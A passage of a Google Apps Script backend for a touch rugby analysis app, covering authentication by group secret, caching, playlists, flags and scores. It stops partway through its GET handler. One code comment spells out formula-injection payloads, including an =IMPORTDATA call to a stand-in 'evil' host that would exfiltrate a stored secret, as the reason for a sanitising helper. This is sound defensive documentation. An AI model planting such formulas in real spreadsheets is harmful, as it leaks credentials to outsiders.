// ── Configuration ──────────────────────────────────────────────
// SHEET_ID holds the game-data tabs (one per game).
// CONTROL_SHEET_ID holds the three control-plane tabs: _groups, _metadata, _live.
const SHEET_ID          = '1B9DwThGoINgicevtjoUDkeQBoGBCD6QFjL0oL7mAU-k';
const CONTROL_SHEET_ID  = '1Km2QtYOKLW-HQudHcfvjEksAZykBbIFKhl4AuA-AEIo';
const VALID_ROLES     = new Set(['viewer', 'staff', 'admin', 'tester']);
// 'tester' (e.g. the beta_tester account) reaches the Viewer Game and nothing
// else: it may only read the game list and event rows it needs for the quiz.
const TESTER_ACTIONS  = new Set(['whoami', 'list', 'all', 'version', 'leaderboard']);   // reads; its only writes are save_flag and save_score
const TESTER_WRITES   = new Set(['save_flag', 'save_score']);
const GROUPS_SHEET    = '_groups';     // reserved tab name for group access table
const METADATA_SHEET  = '_metadata';   // reserved tab name for game metadata
const LIVE_SHEET      = '_live';       // reserved tab name for live game state
// Control-plane tabs the admin sheet editor may read/write (all in CONTROL_SHEET_ID).
const ADMIN_SHEETS    = [GROUPS_SHEET, METADATA_SHEET, LIVE_SHEET];

// User content, not control plane. Deliberately absent from ADMIN_SHEETS: the
// admin sheet editor exists to repair the control tabs by hand, and putting
// every account's playlists in one editable grid buys nothing.
// Viewer Game flags: an append-only log of clips a player reported as unusable or
// as having the wrong answer. Never edits game data — an admin reviews each one.
// Viewer Game scores: one row per finished run, aggregated into the leaderboard.
const SCORES_SHEET     = '_scores';
const SCORE_HEADERS    = ['Score Id', 'Played At', 'Player', 'Group', 'Role', 'Correct', 'Total', 'Types', 'Seconds Before', 'Seconds After'];
const SCORE_MAX_TOTAL  = 100;     // the quiz offers at most this many clips per run
const SCORE_MIN_ANSWERS = 10;     // answers before a player is ranked
const FLAGS_SHEET      = '_flags';
const FLAG_HEADERS     = ['Flag Id', 'Flagged At', 'Flagged By', 'Role', 'Game', 'Time', 'Game Secs', 'Event Type', 'Event Name', 'Question', 'Reason', 'Current Answer', 'Proposed Answer', 'Comment', 'Status', 'Reviewed At'];
const FLAG_REASONS     = new Set(['unusable', 'wrong_answer']);
const FLAG_STATUSES    = new Set(['open', 'resolved', 'dismissed']);
const FLAG_MAX_LEN     = 500;
const PLAYLISTS_SHEET  = '_playlists';
const PLAYLIST_HEADERS = ['Id', 'Owner', 'Name', 'Note', 'Refs', 'Updated At'];
const PLAYLIST_MAX_REFS = 500;
// Truncated rather than rejected: a name/note that's too long is a paste
// accident, not an attack, and a hard failure there would just make someone
// retype the same paste and hit the wall again.
const PLAYLIST_MAX_FIELD_LEN = 200;
// A real ref (game#time#type#name) is well under 100 chars. This leaves
// generous headroom for long game and event names while still refusing a
// single pathological ref large enough to blow out the joined refs cell —
// the risk readPlaylists() can't see coming since it reads the tab raw.
const PLAYLIST_MAX_REF_LEN = 300;
// Generous on purpose — far more playlists than anyone would build by hand —
// but readPlaylists() loads the WHOLE _playlists tab on every action=playlists
// call, from every account, so one owner's unbounded row count becomes
// everyone's slow request. A cap here is the only thing enforcing that.
const PLAYLIST_MAX_PER_OWNER = 200;

// Expected column order (must match what the Python pipeline reads)
// Strike Move is appended LAST so the Python pipeline's positional reads of
// columns 0-6 are unaffected. Every read path maps by header name, so tabs
// written before this column existed simply report '' for it.
// Detail comes after it for the same reason: "key:value; key:value" tags —
// pitch position, and on a try the scorer, side and channel — in one column
// instead of one each, mostly empty. Parsed by TR.parseDetail in js/events.js.
const HEADERS = ['Time', 'Possession Owner', 'Type', 'Name', 'To Review', 'Comment', 'Action Owner', 'Strike Move', 'Detail'];

// Metadata columns appended to action=all rows
const META_COLS = ['Team 1', 'Team 2', 'Competition', 'Year', 'Division', 'Video Name', 'Analyzable', 'ID'];

// ── Auth helper ────────────────────────────────────────────────
// Reads _groups (Group | Secret | Role) → Map<secret, {group, role}>.
// Cached in script cache for CACHE_TTL so we don't hit the sheet on every
// request. The generic cacheClear() does NOT bust this cache; callers that edit
// _groups (the admin editor) must call clearGroupsCache() so a newly-added
// secret is recognised at login immediately instead of after the TTL lapses.
function getGroups() {
  const hit = cacheGet('groups');
  if (hit) {
    try { return new Map(JSON.parse(hit)); } catch (e) {}
  }
  const sheet = SpreadsheetApp.openById(CONTROL_SHEET_ID).getSheetByName(GROUPS_SHEET);
  const map = new Map();
  if (!sheet) return map;
  const values = sheet.getDataRange().getDisplayValues();
  if (values.length < 2) return map;
  const h  = values[0].map(s => String(s).toLowerCase().trim());
  const gi = h.indexOf('group');
  const si = h.indexOf('secret');
  const ri = h.indexOf('role');
  if (si < 0 || ri < 0) return map;
  for (let i = 1; i < values.length; i++) {
    const secret = String(values[i][si] || '').trim();
    const role   = String(values[i][ri] || '').trim().toLowerCase();
    const group  = gi >= 0 ? String(values[i][gi] || '').trim() : '';
    if (secret && VALID_ROLES.has(role)) map.set(secret, { group, role });
  }
  try { cachePut('groups', JSON.stringify([...map])); } catch (e) {}
  return map;
}

function authFor(secret) {
  if (!secret) return null;
  return getGroups().get(String(secret)) || null;
}

// Evict the cached _groups map so the next authFor()/getGroups() re-reads the
// sheet. Call after any write that changes _groups (secrets, roles, groups),
// otherwise login keeps rejecting a just-added secret until the cache expires.
function clearGroupsCache() {
  try { CacheService.getScriptCache().remove('groups'); } catch (e) {}
}

function isAdminSecret(secret) {
  const a = authFor(secret);
  return !!(a && a.role === 'admin');
}

// ── Flag helpers ───────────────────────────────────────────────
// The _flags tab, created on first use. Every cell is written as plain text
// (number format '@') so a time like 0:40 stays "0:40" instead of becoming a
// time value, and sheetSafe() guards against formulas: this tab sits in the same
// spreadsheet as _groups, and testers write free text into it.
function flagsSheet() {
  const ss = SpreadsheetApp.openById(CONTROL_SHEET_ID);
  let sh = ss.getSheetByName(FLAGS_SHEET);
  if (!sh) {
    sh = ss.insertSheet(FLAGS_SHEET);
    sh.appendRow(FLAG_HEADERS);
    sh.setFrozenRows(1);
  }
  return sh;
}

function readFlags() {
  const values = flagsSheet().getDataRange().getDisplayValues();
  if (values.length < 2) return [];
  const h = values[0].map(x => String(x).trim());
  const out = [];
  for (let i = 1; i < values.length; i++) {
    if (!values[i][0]) continue;
    const f = { row: i + 1 };
    FLAG_HEADERS.forEach(name => { const ci = h.indexOf(name); f[name] = ci >= 0 ? String(values[i][ci] || '') : ''; });
    out.push(f);
  }
  return out;
}

// ── Score helpers ──────────────────────────────────────────────
// The _scores tab, created on first use; plain-text cells + sheetSafe, as for flags.
function scoresSheet() {
  const ss = SpreadsheetApp.openById(CONTROL_SHEET_ID);
  let sh = ss.getSheetByName(SCORES_SHEET);
  if (!sh) {
    sh = ss.insertSheet(SCORES_SHEET);
    sh.appendRow(SCORE_HEADERS);
    sh.setFrozenRows(1);
  }
  return sh;
}

// Per-player totals for the leaderboard. Computed here so the page never sees
// the groups or roles behind a score, only names and numbers. Players with fewer
// than SCORE_MIN_ANSWERS answers are listed but not ranked, so one lucky 1/1
// cannot sit on top.
function buildLeaderboard() {
  const values = scoresSheet().getDataRange().getDisplayValues();
  const h = values[0].map(x => String(x).trim()), ci = n => h.indexOf(n);
  const pi = ci('Player'), ki = ci('Correct'), ti = ci('Total'), ai = ci('Played At');
  const by = {};
  for (let i = 1; i < values.length; i++) {
    const name = String(values[i][pi] || '').trim(), correct = Number(values[i][ki]), total = Number(values[i][ti]);
    if (!name || !isFinite(correct) || !isFinite(total) || total < 1) continue;
    const key = name.toLowerCase();
    const p = by[key] || (by[key] = { name, runs: 0, correct: 0, total: 0, best: null, last: '' });
    p.runs++; p.correct += correct; p.total += total;
    p.last = String(values[i][ai] || '') > p.last ? String(values[i][ai] || '') : p.last;
    // Best run: highest accuracy, longer runs first on a tie.
    if (!p.best || correct / total > p.best.correct / p.best.total ||
        (correct / total === p.best.correct / p.best.total && total > p.best.total)) p.best = { correct, total };
  }
  const players = Object.keys(by).map(k => by[k]);
  players.forEach(p => { p.accuracy = p.correct / p.total; p.ranked = p.total >= SCORE_MIN_ANSWERS; });
  players.sort((a, b) => (b.ranked - a.ranked) || (b.accuracy - a.accuracy) || (b.total - a.total) || a.name.localeCompare(b.name));
  return { minAnswers: SCORE_MIN_ANSWERS, players };
}

// ── Playlist helpers ───────────────────────────────────────────
// The _playlists tab, created on first use so a fresh control spreadsheet needs
// no manual setup.
function playlistsSheet() {
  const ss = SpreadsheetApp.openById(CONTROL_SHEET_ID);
  let sh = ss.getSheetByName(PLAYLISTS_SHEET);
  if (!sh) {
    sh = ss.insertSheet(PLAYLISTS_SHEET);
    sh.appendRow(PLAYLIST_HEADERS);
  }
  return sh;
}

// Every playlist row. `row` is the 1-based sheet row, so a write can address it
// directly rather than searching again. Never cached: the tab is small, it
// changes on every edit, and the action=version fast-path must not let a client
// skip a playlist change.
function readPlaylists() {
  const values = playlistsSheet().getDataRange().getDisplayValues();
  if (values.length < 2) return [];
  const h  = values[0].map(s => String(s).toLowerCase().trim());
  const ii = h.indexOf('id'), oi = h.indexOf('owner'), ni = h.indexOf('name');
  const ti = h.indexOf('note'), ri = h.indexOf('refs'), ui = h.indexOf('updated at');
  if (ii < 0 || oi < 0) return [];
  const out = [];
  for (let i = 1; i < values.length; i++) {
    const id = String(values[i][ii] || '').trim();
    if (!id) continue;
    out.push({
      row:     i + 1,
      id:      id,
      owner:   String(values[i][oi] || '').trim(),
      name:    ni >= 0 ? String(values[i][ni] || '') : '',
      note:    ti >= 0 ? String(values[i][ti] || '') : '',
      refs:    ri >= 0 ? String(values[i][ri] || '').split('\n').map(s => s.trim()).filter(Boolean) : [],
      updated: ui >= 0 ? String(values[i][ui] || '') : '',
    });
  }
  return out;
}

// Sheets evaluates a leading '=', '+' or '-' as a formula and a leading '@' as
// a range name — and readPlaylists() reads the tab back with
// getDisplayValues(), which is the EVALUATED text, which action=playlists then
// hands straight to the caller. Without this, any caller with a valid secret
// (viewer included — the save path has no role gate, by design) could save a
// playlist named `=TEXTJOIN(",",1,_groups!A:C)` and read back every group,
// secret and role in the app, because _playlists lives in the same spreadsheet
// as _groups. `=IMPORTDATA("https://evil/?x="&_groups!B2)` would exfiltrate it
// without even reading the row back.
//
// A leading apostrophe is the Sheets convention for "this cell is text": the
// apostrophe is a format marker, not part of the value, so getDisplayValues()
// omits it again and a playlist honestly named "-5m clips" round-trips
// unchanged rather than coming back corrupted.
function sheetSafe(s) {
  const v = String(s == null ? '' : s);
  const t = v.trim();
  if (/^[=+\-@]/.test(t)) return "'" + v;
  // A leading apostrophe IS Sheets' "treat this as text" marker, so it gets
  // consumed on write just like the formula characters above — a playlist
  // named "'19 season" would otherwise read back as "19 season". Escaping it
  // with a second apostrophe round-trips losslessly: the marker is consumed,
  // the escaped one stays as the value's real leading character.
  if (t.charAt(0) === "'") return "'" + v;
  return v;
}

// The only ref shape the client ever sends is TR.evId's: game#time#type#name,
// with a numeric time. Anything else is not a legitimate request, so it is
// refused rather than stored — refs are the one field a caller can fill with
// arbitrary text and have read back verbatim, and a formula hidden in one of
// them is the same leak as a formula in the name.
function validPlaylistRef(r) {
  const s = String(r);
  if (s.length > PLAYLIST_MAX_REF_LEN) return false;
  const p = s.split('#');
  return p.length >= 4 && p[0] !== '' && /^\d+(?:\.\d+)?$/.test(p[1]);
}

// The playlist row this secret owns, or null. Ownership is checked here on
// every write and never trusted from the client, the same way canEditGame
// guards a game tab.
function ownedPlaylist(secret, id) {
  if (!secret || !id) return null;
  const want = String(id);
  return readPlaylists().find(p => p.id === want && p.owner === String(secret)) || null;
}

// Serialises the two playlist paths that look up a row index (ownedPlaylist)
// and then act on that same index in a later, separate call: update-by-id and
// delete. _playlists is one sheet shared by every account, so between the
// lookup and the write a concurrent request for a DIFFERENT account could
// delete a row above the one this request found, shifting every row below it
// up by one — the index read here would then belong to someone else's
// playlist by the time it's used. Every other handler in this file (game
// rows, admin sheet edits) overwrites what it addressed by name or time and
// is safe to repeat, so it never needs this; deleteRow is the one operation
// on this sheet that renumbers rows out from under a concurrent reader, so it
// and its paired read are the only things that need to run under a lock.
// fn must do its lookup-then-write entirely inside the callback so both
// happen under the same lock; its return value (a json(...) response) is
// passed straight through.
function withPlaylistLock(fn) {
  const lock = LockService.getScriptLock();
  try {
    lock.waitLock(10000);
  } catch (e) {
    return json({ ok: false, error: 'Playlist is busy, try again.' });
  }
  try {
    return fn();
  } finally {
    lock.releaseLock();
  }
}

// ── Metadata helper ────────────────────────────────────────────
// Reads _metadata sheet and returns { [sheetName]: { team1, team2, competition, year, division } }
function getMetadata() {
  const sheet = SpreadsheetApp.openById(CONTROL_SHEET_ID).getSheetByName(METADATA_SHEET);
  if (!sheet) return {};

  const values = sheet.getDataRange().getDisplayValues();
  if (values.length < 2) return {};

  const h    = values[0].map(s => s.toLowerCase().trim());
  const col  = name => h.indexOf(name);
  const ni   = col('sheet name'), t1i = col('team 1'), t2i = col('team 2');
  const ci   = col('competition'), yi = col('year'), di = col('division');
  const vi   = col('video name'), ai = col('analyzable'), yui = col('youtube link');
  const idi  = col('id');
  const goi  = col('gcs object');      // object path within the configured GCS bucket
  const ggi  = col('groups');          // space-separated list of group names allowed to see this game
  const cmi  = col('comment');         // free-form game-level note
  const voi  = col('video offset');    // seconds added to game time to get video time (video start alignment)

  const meta = {};
  values.slice(1).forEach(row => {
    const name = row[ni];
    if (!name) return;
    meta[name] = {
      team1:       t1i >= 0 ? row[t1i] : '',
      team2:       t2i >= 0 ? row[t2i] : '',
      competition: ci  >= 0 ? row[ci]  : '',
      year:        yi  >= 0 ? row[yi]  : '',
      division:    di  >= 0 ? row[di]  : '',
      video:       vi  >= 0 ? row[vi]  : '',
      analyzable:  ai  >= 0 ? row[ai]  : '',
      youtubelink: yui >= 0 ? row[yui] : '',
      id:          idi >= 0 ? row[idi] : '',
      gcsObject:   goi >= 0 ? row[goi] : '',
      groups:      ggi >= 0 ? String(row[ggi] || '').trim().split(/\s+/).filter(Boolean) : [],
      comment:     cmi >= 0 ? row[cmi] : '',
      videoOffset: voi >= 0 ? (Number(row[voi]) || 0) : 0,
    };
  });
  return meta;
}

// True when `auth` (from authFor) is allowed to see the given game's meta entry.
// Admins always pass. The literal group "ALL" (case-insensitive) is a wildcard —
// any authenticated user can see games tagged with it. Otherwise the caller's
// group must appear in the game's Groups cell.
function canSeeGame(auth, gameMeta) {
  if (!auth) return false;
  if (auth.role === 'admin') return true;
  if (auth.role === 'tester') return true;   // reads every game; TESTER_ACTIONS blocks all writes
  const gs = (gameMeta && gameMeta.groups) || [];
  if (gs.some(g => String(g).toUpperCase() === 'ALL')) return true;
  if (!auth.group) return false;
  return gs.indexOf(auth.group) >= 0;
}

// True when `auth` may edit a game's video links (backfill_youtube/gcs). Admins
// always pass; staff may edit only games their group can already see, so they
// can't touch games outside their group by POSTing a raw sheetName.
function canEditGame(auth, sheetName) {
  if (auth && auth.role === 'admin') return true;
  return canSeeGame(auth, getMetadata()[sheetName]);
}

// True when `auth` may OVERWRITE an existing game tab. Admins always; staff only
// when their group is explicitly attached to the game. Stricter than canSeeGame:
// the "ALL" wildcard grants read visibility, not override rights, and viewers
// never qualify — overriding a tab is destructive, so it needs real ownership.
function canOverrideGame(auth, sheetName) {
  if (!auth) return false;
  if (auth.role === 'admin') return true;
  if (auth.role !== 'staff' || !auth.group) return false;
  const meta = getMetadata()[sheetName];
  const gs = (meta && meta.groups) || [];
  return gs.indexOf(auth.group) >= 0;
}

// ── Cache helpers ───────────────────────────────────────────────
const CACHE_TTL = 300; // seconds (5 min) — the default, for unversioned entries
// Entries whose key carries the data version (list / all / one game) can never
// be served stale — any write moves the version, so the old key just goes
// unread — and so can live much longer. Fewer cold rebuilds of action=all,
// which reads every game tab, is most of the point.
const VERSIONED_TTL = 3600;  // 1 hour

// CacheService takes at most 100 KB per entry. action=all is ~1 MB of JSON, so
// it was never cached and every request rebuilt it from every tab (20-40s).
// Large values are gzipped and base64'd (~1 MB → ~65 KB), and if that still
// doesn't fit, split across numbered keys written and read in one call each.
const CACHE_ENTRY_MAX = 95000;
const GZ_PREFIX = 'gz:';
const CHUNK_PREFIX = 'chunks:';

function cacheGet(key) {
  try {
    const cache = CacheService.getScriptCache();
    return cacheDecode(cache, key, cache.get(key));
  } catch (e) { return null; }
}

// A stored value back to the string that was put: as is, gunzipped, or its
// chunks fetched and joined first. null when anything is missing.
function cacheDecode(cache, key, v) {
  try {
    if (v == null) return null;
    if (v.indexOf(CHUNK_PREFIX) === 0) {
      const n = parseInt(v.slice(CHUNK_PREFIX.length), 10);
      const keys = []; for (let i = 0; i < n; i++) keys.push(key + '#' + i);
      const parts = cache.getAll(keys);
      if (keys.some(k => parts[k] == null)) return null;      // a chunk aged out — rebuild
      v = keys.map(k => parts[k]).join('');
    }
    if (v.indexOf(GZ_PREFIX) === 0) {
      const bytes = Utilities.base64Decode(v.slice(GZ_PREFIX.length));
      return Utilities.ungzip(Utilities.newBlob(bytes, 'application/x-gzip')).getDataAsString('UTF-8');
    }
    return v;
  } catch (e) { return null; }
}

// Many keys in one round trip — the per-game blocks of action=all.
function cacheGetMany(keys) {
  const out = {};
  if (!keys.length) return out;
  try {
    const cache = CacheService.getScriptCache();
    const raw = cache.getAll(keys);
    keys.forEach(k => { const v = cacheDecode(cache, k, raw[k]); if (v != null) out[k] = v; });
  } catch (e) {}
  return out;
}

// ── Per-game revisions ─────────────────────────────────────────
// The data version moves on every write anywhere, which is right for clients
// deciding whether to refetch — but it made every cached game stale when any
// one game changed, so the first read after a push rebuilt all of them. Each
// game now also has its own revision, bumped only when that game's rows
// change, and its cached rows are keyed by that: a push re-reads one tab.
const REV_PREFIX = 'rev:';
// Keyed by revision, so these can't go stale; the cache's own maximum.
const BLOCK_TTL = 21600;   // 6 hours

function bumpGameRev(sheetName) {
  if (!sheetName) return;
  try {
    const props = PropertiesService.getScriptProperties();
    props.setProperty(REV_PREFIX + sheetName, nextStamp(props.getProperty(REV_PREFIX + sheetName)));
  } catch (e) {}
}

function gameRevs() {
  const out = {};
  try {
    const all = PropertiesService.getScriptProperties().getProperties();
    Object.keys(all).forEach(k => { if (k.indexOf(REV_PREFIX) === 0) out[k.slice(REV_PREFIX.length)] = all[k]; });
  } catch (e) {}
  return out;
}

// _metadata, cached by data version: every metadata write bumps the version,
// so this can't go stale, and the many reads between writes skip the sheet.
function getMetadataCached(version) {
  const key = 'meta:v' + version;
  const hit = cacheGet(key);
  if (hit) { try { return JSON.parse(hit); } catch (e) {} }
  const meta = getMetadata();
  cachePut(key, JSON.stringify(meta), VERSIONED_TTL);
  return meta;
}

// Several entries at once: the ones that fit go in one putAll call, the rest
// (rare — a game over ~95 KB) through cachePut's gzip / chunk path.
function cachePutMany(map, ttl) {
  const small = {};
  Object.keys(map).forEach(k => {
    const v = map[k];
    if (v && v.length < CACHE_ENTRY_MAX) small[k] = v; else cachePut(k, v, ttl);
  });
  try { if (Object.keys(small).length) CacheService.getScriptCache().putAll(small, ttl || CACHE_TTL); } catch (e) {}
}

function cachePut(key, str, ttl) {
  try {
    if (!str) return;
    const cache = CacheService.getScriptCache();
    const life  = ttl || CACHE_TTL;
    if (str.length < CACHE_ENTRY_MAX) { cache.put(key, str, life); return; }
    const gz = GZ_PREFIX + Utilities.base64Encode(Utilities.gzip(Utilities.newBlob(str, 'application/json', 'v.json')).getBytes());
    if (gz.length < CACHE_ENTRY_MAX) { cache.put(key, gz, life); return; }
    const parts = {};
    let n = 0;
    for (let i = 0; i < gz.length; i += CACHE_ENTRY_MAX) parts[key + '#' + (n++)] = gz.slice(i, i + CACHE_ENTRY_MAX);
    if (n > 20) return;                                         // ~1.9 MB compressed: don't flood the cache
    cache.putAll(parts, life);
    cache.put(key, CHUNK_PREFIX + n, life);                     // header last, so a reader never sees a half-written set
  } catch (e) {}
}

// ── Game rows: cache, then snapshot, then the sheet ────────────
// CacheService keeps an entry 6 hours at most, and new games tend to land after
// a quiet spell — so the first read after a push often found every game's rows
// gone and re-read all the tabs (20-40 s). The snapshot is a Drive file holding
// every game's rows with the revision they were read at; it doesn't expire, so
// a cold rebuild reads it once and then only the games whose revision moved.
// An entry is used only when its revision matches, so it can't go stale for a
// write made through this script. A hand edit to a game tab needs the
// onGameDataEdit trigger (which bumps the revision), as the clients do already;
// an admin's action=all&fresh=1 re-reads every tab and rewrites the snapshot.
const SNAPSHOT_PROP = 'snapshotFileId';
const SNAPSHOT_NAME = 'touch-rugby-analyzer cache snapshot (safe to delete).txt';

function snapshotFile() {
  const id = PropertiesService.getScriptProperties().getProperty(SNAPSHOT_PROP);
  if (id) { try { const f = DriveApp.getFileById(id); if (!f.isTrashed()) return f; } catch (e) {} }
  return null;
}

// { [sheetName]: { rev, rows } } — {} when there's none or it can't be read.
function readSnapshot() {
  try {
    const f = snapshotFile();
    const s = f && f.getBlob().getDataAsString();
    if (!s) return {};
    const str = Utilities.ungzip(Utilities.newBlob(Utilities.base64Decode(s), 'application/x-gzip')).getDataAsString('UTF-8');
    return JSON.parse(str).games || {};
  } catch (e) { return {}; }
}

function writeSnapshot(games) {
  try {
    const str = JSON.stringify({ games });
    const content = Utilities.base64Encode(Utilities.gzip(Utilities.newBlob(str, 'application/json', 's.json')).getBytes());
    const f = snapshotFile();
    if (f) { f.setContent(content); return; }
    const created = DriveApp.createFile(SNAPSHOT_NAME, content, 'text/plain');
    PropertiesService.getScriptProperties().setProperty(SNAPSHOT_PROP, created.getId());
  } catch (e) {}
}

// A tab's display values → its rows in HEADERS order (by name, case-insensitive).
function blockFromValues(values) {
  const sheetHeaders = values.length ? values[0].map(h => String(h).trim().toLowerCase()) : [];
  const colIndices   = HEADERS.map(h => sheetHeaders.indexOf(h.toLowerCase()));
  return values.slice(1).map(row => colIndices.map(c => c >= 0 ? row[c] : ''));
}

const blockKey = (name, revs) => 'blk:' + name + ':r' + (revs[name] || '0');

// Every given game's rows, from the cache where it has them, else the
// snapshot where its revision matches, else the tab itself. Whatever had to
// come from further down goes back into the cache, and the snapshot is
// rewritten when it was missing or behind on any game. `allNames` (every game
// in _metadata) lets it drop games that have since been deleted.
function gameBlocks(sheets, allNames, fresh) {
  const revs = gameRevs();
  const out = {};
  const cached = fresh ? {} : cacheGetMany(sheets.map(sh => blockKey(sh.getName(), revs)));
  sheets.forEach(sh => {
    const v = cached[blockKey(sh.getName(), revs)];
    if (v != null) { try { out[sh.getName()] = JSON.parse(v); } catch (e) {} }
  });
  const missing = sheets.filter(sh => !out[sh.getName()]);
  if (!missing.length) return out;

  const snap = readSnapshot();
  const toCache = {};
  missing.forEach(sh => {
    const name = sh.getName(), rev = revs[name] || '0', s = snap[name];
    out[name] = (!fresh && s && s.rev === rev) ? s.rows : blockFromValues(sh.getDataRange().getDisplayValues());
    toCache[blockKey(name, revs)] = JSON.stringify(out[name]);
  });
  cachePutMany(toCache, BLOCK_TTL);

  let behind = false;
  Object.keys(out).forEach(name => {
    const rev = revs[name] || '0';
    if (!snap[name] || snap[name].rev !== rev) { snap[name] = { rev, rows: out[name] }; behind = true; }
  });
  Object.keys(snap).forEach(name => { if (!allNames.has(name)) { delete snap[name]; behind = true; } });
  if (behind) writeSnapshot(snap);
  return out;
}

// Straight after a write to one game: put its rows in the cache under the new
// revision, both shapes (action=all's block and the one-game read), so the
// first reader afterwards doesn't have to open the tab.
function warmGame(sheetName, sheet) {
  try {
    sheet = sheet || SpreadsheetApp.openById(SHEET_ID).getSheetByName(sheetName);
    if (!sheet) return;
    const values = sheet.getDataRange().getDisplayValues();
    const rev = PropertiesService.getScriptProperties().getProperty(REV_PREFIX + sheetName) || '0';
    const map = {};
    map['sheet:' + sheetName + ':r' + rev] = JSON.stringify(values);
    map['blk:' + sheetName + ':r' + rev]   = JSON.stringify(blockFromValues(values));
    cachePutMany(map, BLOCK_TTL);
  } catch (e) {}
}

// ── Tab ownership tokens ───────────────────────────────────────
// Maps a game tab name → the client-minted token that created it, so the same
// session can re-push (overwrite) a freshly-created game without admin override.
// Stored in persistent Script Properties (survives cache eviction). Volume is
// low (one key per game tab) so unbounded growth is not a concern.
function creatorTokenKey(sheetName) { return 'creator:' + sheetName; }

function getCreatorToken(sheetName) {
  try { return PropertiesService.getScriptProperties().getProperty(creatorTokenKey(sheetName)); }
  catch (e) { return null; }
}

function setCreatorToken(sheetName, token) {
  try {
    const props = PropertiesService.getScriptProperties();
    if (token) props.setProperty(creatorTokenKey(sheetName), token);
    else       props.deleteProperty(creatorTokenKey(sheetName));
  } catch (e) {}
}

function cacheClear() {
  // The list/all caches are keyed by version (key = '<list|all>:v<version>:<group>'),
  // so bumping the version below makes every existing entry unreachable — old keys
  // simply age out via CACHE_TTL. A bare removeAll(['list','all']) here was a no-op:
  // those unsuffixed keys are never written. The 'groups' cache is intentionally NOT
  // busted on writes (it's refreshed on its own schedule). Every cacheClear() site is
  // a write, and the version bump is what reliably forces clients to refetch — Drive's
  // getLastUpdated lags SpreadsheetApp writes, so we use an explicit counter instead.
  try { SpreadsheetApp.flush(); } catch (e) {}
  bumpVersion();
}

// Monotonic write counter stored in ScriptProperties. Bumped on every write
// via cacheClear() and consulted by getSheetVersion(). Replaces the previous
// Drive-getLastUpdated approach, which could lag writes by several seconds
// and cause clients to skip refetches and serve stale localStorage caches.
const VERSION_PROP = 'sheetVersion';

// Always moves forward, even for two writes in the same millisecond — a
// version that didn't change would let a client miss the second write.
function nextStamp(prev) {
  const p = Number(prev) || 0;
  return String(Math.max(Date.now(), p + 1));
}

function bumpVersion() {
  try {
    const props = PropertiesService.getScriptProperties();
    props.setProperty(VERSION_PROP, nextStamp(props.getProperty(VERSION_PROP)));
  } catch (e) {}
}

function getSheetVersion() {
  try {
    const props  = PropertiesService.getScriptProperties();
    const stored = props.getProperty(VERSION_PROP);
    if (stored) return Number(stored);
    // Cold start: seed from Drive so any clients with pre-existing caches
    // still validate on the first call. Max across both spreadsheets — game
    // tabs live in SHEET_ID, but _metadata (which the list reads) lives in
    // CONTROL_SHEET_ID, so either one being newer should bust stale clients.
    let seed = 0;
    try {
      const t1 = DriveApp.getFileById(SHEET_ID).getLastUpdated().getTime();
      const t2 = DriveApp.getFileById(CONTROL_SHEET_ID).getLastUpdated().getTime();
      seed = Math.max(t1, t2);
    } catch (e) {}
    if (!seed) seed = Date.now();
    props.setProperty(VERSION_PROP, String(seed));
    return seed;
  } catch (e) { return 0; }
}

// ── Installable onEdit trigger ─────────────────────────────────
// Invalidates the list/all caches when _metadata is edited directly in the
// Sheets UI. Apps-Script-driven writes already call cacheClear(), but manual
// edits (toggling Analyzable, updating YouTube Link, changing Groups, adding
// a new game row) bypass that path and would otherwise sit behind the 5-min
// CACHE_TTL.
//
// One-time install (in the Apps Script editor):
//   Triggers → Add Trigger:
//     Function:           onMetadataEdit
//     Event source:       From spreadsheet
//     Select spreadsheet: the spreadsheet whose ID matches CONTROL_SHEET_ID
//     Event type:         On edit
// Re-install if CONTROL_SHEET_ID changes.
// Installable trigger on CONTROL_SHEET_ID. Covers _groups as well as
// _metadata: editing a secret's group by hand changes which games that account
// can see, and without this the change sat behind the groups cache and an
// unbumped version until something unrelated wrote.
function onMetadataEdit(e) {
  try {
    if (!e || !e.range) return;
    const name = e.range.getSheet().getName();
    if (name !== METADATA_SHEET && name !== GROUPS_SHEET) return;
    if (name === GROUPS_SHEET) clearGroupsCache();
    cacheClear();
  } catch (err) {}
}

// Installable trigger on SHEET_ID — the spreadsheet holding the game tabs.
// There was none, so correcting a name, a comment or a timestamp directly in
// the Sheets UI bumped nothing. Every page now skips the full refetch while the
// version is unchanged, so a hand edit would otherwise never reach anyone.
// Install with: Apps Script editor → Triggers → Add Trigger → onGameDataEdit,
// from spreadsheet, On edit, choosing the game-data spreadsheet.
function onGameDataEdit(e) {
  try {
    if (!e || !e.range) return;
    bumpGameRev(e.range.getSheet().getName());
    cacheClear();
  } catch (err) {}
}

function rawJson(str) {
  return ContentService.createTextOutput(str).setMimeType(ContentService.MimeType.JSON);
}

// ── GET — list sheets or fetch rows from a tab ─────────────────
// Which code a deployment is actually running. The web app keeps serving the
// version last deployed, whatever is saved in the editor, and the responses
// look the same either way — so bump this with every Apps Script change and
// check it with ?action=build after deploying.
const BUILD = '2026-10-13 row-match';

// Writes and reads back a small and a large (compressed) entry through the
// cache helpers, so a deploy can be checked end to end without logs.
function cacheSelfTest() {
  const t0 = Date.now(), tag = String(t0);
  const big = JSON.stringify({ tag, rows: Array.from({ length: 6000 }, (_, i) => ['00:01:23', 'Team 1', 'Touch', 'Touch ' + (i % 5 + 1), 'pos:41,58']) });
  cachePut('selftest:small', tag, 60);
  cachePut('selftest:big', big, 60);
  const small = cacheGet('selftest:small') === tag;
  const large = cacheGet('selftest:big') === big;
  return { small, large, largeKB: Math.round(big.length / 1024), ms: Date.now() - t0 };
}

function doGet(e) {
  try {
    // action=build → which code this deployment runs, and whether its cache
    // works. Public and cheap; reveals nothing about any game.
    if (e.parameter.action === 'build') {
      // caps: what this build can do, for clients that need to know first.
      return json({ ok: true, build: BUILD, caps: ['row-match'], cache: cacheSelfTest() });
    }

    // action=live → current live game states. PUBLIC endpoint: no secret
    // required and no group filtering, so the live scoreboard is shareable to
    // spectators without a login. Handled before the auth gate below.
    if (e.parameter.action === 'live') {
      const sheet = SpreadsheetApp.openById(CONTROL_SHEET_ID).getSheetByName(LIVE_SHEET);
      if (!sheet) return json({ ok: true, games: [] });
      const values = sheet.getDataRange().getDisplayValues();
      if (values.length < 2) return json({ ok: true, games: [] });
      const h   = values[0].map(s => s.toLowerCase().trim());
      const col = name => h.indexOf(name);
      const ni  = col('sheet name'), t1i = col('team 1'), t2i = col('team 2');
      const s1i = col('score 1'),    s2i = col('score 2');
      const tsi = col('time seconds'), uai = col('updated at');
      const po1i = col('poss 1'),  po2i = col('poss 2');
      const cm1i = col('comps 1'), cm2i = col('comps 2');
      const fini = col('finished');
